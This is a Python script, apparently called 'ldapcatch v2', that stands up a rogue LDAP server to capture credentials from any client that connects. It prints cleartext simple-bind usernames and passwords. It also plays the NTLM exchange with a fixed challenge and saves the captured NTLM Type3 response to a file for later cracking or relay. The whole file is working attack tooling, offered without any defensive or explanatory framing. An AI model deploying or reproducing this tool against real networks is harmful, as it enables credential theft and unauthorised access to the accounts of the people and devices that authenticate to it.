#!/usr/bin/env python3
import socket, sys, threading, binascii, struct
PORT = int(sys.argv[1]) if len(sys.argv)>1 else 1389
def hd(b): 
    a=''.join(chr(c) if 32<=c<127 else '.' for c in b); return binascii.hexlify(b).decode(), a
def rdlen(b,i):
    l=b[i]; i+=1
    if l & 0x80:
        n=l&0x7f; l=int.from_bytes(b[i:i+n],'big'); i+=n
    return l,i
def parse_bind(data):
    i=0
    if data[i]!=0x30: return None
    _,i=rdlen(data,i)
    if data[i]!=0x02: return None
    ml,i=rdlen(data,i); mid=int.from_bytes(data[i:i+ml],'big'); i+=ml
    if data[i]!=0x60: return None
    _,i=rdlen(data,i)
    if data[i]!=0x02: return None
    vl,i=rdlen(data,i); i+=vl
    nl,i2=rdlen(data,i+1); name=data[i2:i2+nl].decode('utf8','replace'); i=i2+nl
    auth=data[i]; al,i3=rdlen(data,i+1); authdata=data[i3:i3+al]
    return {'mid':mid,'name':name,'authtag':auth,'authdata':authdata}
def bind_resp(mid, rc=0, saslcreds=None):
    body=bytes([0x0a,0x01,rc,0x04,0x00,0x04,0x00])
    if saslcreds is not None:
        body+=bytes([0x87,len(saslcreds)])+saslcreds
    op=bytes([0x61,len(body)])+body
    midb=bytes([0x02,0x01,mid & 0xff])
    return bytes([0x30,len(midb)+len(op)])+midb+op
def ntlm_type2():
    import base64
    sig=b'NTLMSSP\x00'; msgtype=struct.pack('<I',2)
    target=b'REINFORCEMENT'.decode().encode('utf-16le')
    tgt=struct.pack('<HHI',len(target),len(target),56)
    flags=struct.pack('<I',0xe28a8215)
    chal=b'\x11\x22\x33\x44\x55\x66\x77\x88'
    reserved=b'\x00'*8; ti=struct.pack('<HHI',0,0,56+len(target))
    return sig+msgtype+tgt+flags+chal+reserved+ti+target
def handle(c,a):
    try:
        for rnd in range(4):
            data=c.recv(16384)
            if not data: return
            hx,asc=hd(data)
            print(f"\n[+] {a[0]}:{a[1]} rnd{rnd} ({len(data)}b)\n    HEX: {hx[:400]}\n    ASC: {asc[:200]}",flush=True)
            pb=parse_bind(data)
            if not pb:
                print("    (nao e bind)",flush=True); continue
            if pb['authtag']==0x80:
                print(f"    *** SIMPLE BIND ***\n    DN  = {pb['name']}\n    PWD = {pb['authdata'].decode('utf8','replace')}",flush=True)
                c.sendall(bind_resp(pb['mid'],0)); continue
            elif pb['authtag']==0xa3:
                ad=pb['authdata']
                if b'NTLMSSP' in ad:
                    idx=ad.find(b'NTLMSSP')
                    mtype=struct.unpack('<I',ad[idx+8:idx+12])[0]
                    if mtype==1:
                        print("    SASL NTLM Type1 -> mando Type2",flush=True)
                        c.sendall(bind_resp(pb['mid'],14,ntlm_type2()))
                        continue
                    elif mtype==3:
                        print(f"    *** SASL NTLM Type3 capturado ({len(ad)-idx}b) ***",flush=True)
                        open('/tmp/ldap_ntlm_type3.bin','wb').write(ad[idx:])
                        c.sendall(bind_resp(pb['mid'],0)); continue
                else:
                    print(f"    SASL mech: {ad[:40]}",flush=True)
                    c.sendall(bind_resp(pb['mid'],0))
            else:
                print(f"    authtag=0x{pb['authtag']:02x} data={pb['authdata'][:60]}",flush=True)
                c.sendall(bind_resp(pb['mid'],0))
    except Exception as e:
        print(f"    err: {e}",flush=True)
    finally:
        c.close()
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(('0.0.0.0',PORT)); s.listen(5)
print(f"[*] ldapcatch v2 na 0.0.0.0:{PORT}",flush=True)
while True:
    c,a=s.accept(); threading.Thread(target=handle,args=(c,a),daemon=True).start()
